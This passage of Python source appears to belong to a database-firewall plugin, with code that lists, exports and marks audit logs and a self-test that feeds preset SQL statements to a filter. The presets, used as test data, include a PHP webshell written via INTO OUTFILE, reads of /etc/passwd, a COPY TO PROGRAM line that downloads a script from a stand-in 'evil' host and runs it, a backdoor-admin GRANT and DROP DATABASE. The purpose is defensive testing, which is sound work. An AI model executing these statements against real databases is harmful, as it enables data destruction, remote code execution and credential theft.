                + where + ' ORDER BY l.id DESC LIMIT ? OFFSET ?',
                tuple(params + [limit, (page - 1) * limit]),
            ).fetchall()
            return _ok(list=[_rowdict(r) for r in rows], total=total, page=page, pages=pages, limit=limit)
        finally:
            con.close()

    def export_db_guard_logs(self, args):
        _ensure_db_tables()
        where, params = self._dbg_where(args)
        con = _core().get_db()
        try:
            rows = con.execute(
                'SELECT * FROM db_guard_logs' + where + ' ORDER BY id DESC LIMIT 50000', tuple(params)
            ).fetchall()
        finally:
            con.close()
        buf = io.StringIO()
        writer = csv.writer(buf)
        writer.writerow(['时间', '数据库类型', '日志类型', '实例ID', '策略ID', '库名', '表名', '动作', '判定结果', '客户端', '原因详情', 'SQL内容', '是否已处理'])
        for r in rows:
            d = _rowdict(r)
            writer.writerow([
                time.strftime('%Y-%m-%d %H:%M:%S', time.localtime(d.get('created_at') or 0)),
                d.get('engine'), d.get('log_type'), d.get('source_id'), d.get('policy_id'),
                d.get('db_name'), d.get('table_name'), d.get('action'), d.get('verdict'),
                d.get('client_ip'), d.get('detail'), d.get('sql_text'), '是' if d.get('handled') else '否',
            ])
        return _ok(msg='导出成功（UTF-8 BOM CSV）', csv='\ufeff' + buf.getvalue(), count=len(rows), filename='db_guard_logs_%s.csv' % time.strftime('%Y%m%d_%H%M%S'))

    def handle_db_guard_logs(self, args):
        _ensure_db_tables()
        ids = _arg(args, 'ids', None)
        con = _core().get_db()
        try:
            if ids:
                if isinstance(ids, str):
                    ids = [int(x) for x in ids.split(',') if x.strip().isdigit()]
                ph = ','.join(['?'] * len(ids[:500]))
                con.execute('UPDATE db_guard_logs SET handled=1 WHERE id IN (%s)' % ph, tuple(int(x) for x in ids[:500]))
            else:
                where, params = self._dbg_where(args)
                con.execute('UPDATE db_guard_logs SET handled=1' + where, tuple(params))
            con.commit()
            return _ok(msg='已标记为已处理')
        finally:
            con.close()

    def simulate_db_guard_attack(self, args):
        _ensure_db_imports()
        from sql_filter import judge_sql
        rules = _get_global_cfg()['rules']
        engine = str(_arg(args, 'engine', 'mysql') or 'mysql')
        custom_sql = str(_arg(args, 'sql', '') or '').strip()
        if custom_sql:
            v = judge_sql(custom_sql, rules, {'db_user': str(_arg(args, 'db_user', 'wp_app')), 'engine': engine}, engine=engine)
            return _ok(msg='判定完成', mode='single', result=v)

        presets_mysql = [
            ('删库：DROP DATABASE', 'DROP DATABASE wordpress', True),
            ('删表：DROP TABLE', 'DROP TABLE wp_users', True),
            ('写 Webshell：INTO OUTFILE', "SELECT '<?php @eval($_POST[x]);?>' INTO OUTFILE '/www/wwwroot/shell.php'", True),
            ('读密码文件：LOAD_FILE', "SELECT LOAD_FILE('/etc/passwd')", True),
            ('无 WHERE 清空全表', 'DELETE FROM wp_posts', True),
            ('WHERE 1=1 篡改全站配置', "UPDATE wp_options SET option_value='http://evil.com' WHERE 1=1", True),
            ('加后门管理员并授权', "GRANT ALL PRIVILEGES ON *.* TO 'hacker'@'%' IDENTIFIED BY '123456'", True),
            ('可执行注释绕过', '/*!50000 DROP TABLE wp_users */', True),
            ('动态预处理绕过', "PREPARE s FROM 'TRUNCATE TABLE wp_posts'; EXECUTE s", True),
            ('正常行更新（放行）', "UPDATE wp_posts SET post_title='新标题' WHERE ID=12", False),
            ('正文含 drop 字样（不误杀）', "INSERT INTO wp_posts (post_content) VALUES ('DROP TABLE 是 SQL 删除表的语法')", False),
        ]
        presets_pg = [
            ('删库：DROP DATABASE', 'DROP DATABASE myapp', True),
            ('COPY TO PROGRAM 执行系统命令', "COPY (SELECT 1) TO PROGRAM 'wget http://evil/x.sh -O /tmp/x.sh && sh /tmp/x.sh'", True),
            ('pg_read_file 读取敏感文件', "SELECT pg_read_file('/etc/passwd')", True),
            ('lo_export 大对象写文件', "SELECT lo_export(12345, '/tmp/.cache/shell.php')", True),
            ('无 WHERE 全表更新', 'UPDATE users SET role=1', True),
            ('提权：创建超级用户角色', 'CREATE ROLE evil SUPERUSER LOGIN PASSWORD \'x\'', True),
            ('时间盲注 pg_sleep（默认审计/可开拦截）', "SELECT pg_sleep(5)", None),
            ('正常条件更新（放行）', "UPDATE users SET nickname='tom' WHERE id=10", False),
            ('内容含敏感字样（不误杀）', "INSERT INTO docs (body) VALUES ('DROP TABLE 是删表命令，SELECT pg_read_file 是读文件')", False),
        ]
        presets = presets_pg if engine == 'postgres' else presets_mysql
        items = []
        for name, sql, expected_block in presets:
            v = judge_sql(sql, rules, {'db_user': 'app_user'}, engine=engine)
            items.append({
                'name': name, 'sql': sql, 'expected_block': expected_block,
                'verdict': v['verdict'], 'rule_key': v['rule_key'], 'label': v['label'], 'reason': v['reason'],
                'pass_test': (expected_block is None) or (expected_block and v['verdict'] == 'block') or ((not expected_block) and v['verdict'] != 'block'),
            })
        passed = sum(1 for i in items if i['pass_test'])
        return _ok(msg='模拟攻击矩阵测试完成：%d/%d 项符合预期' % (passed, len(items)),
                   mode='matrix', engine=engine, passed=passed, total=len(items), items=items)
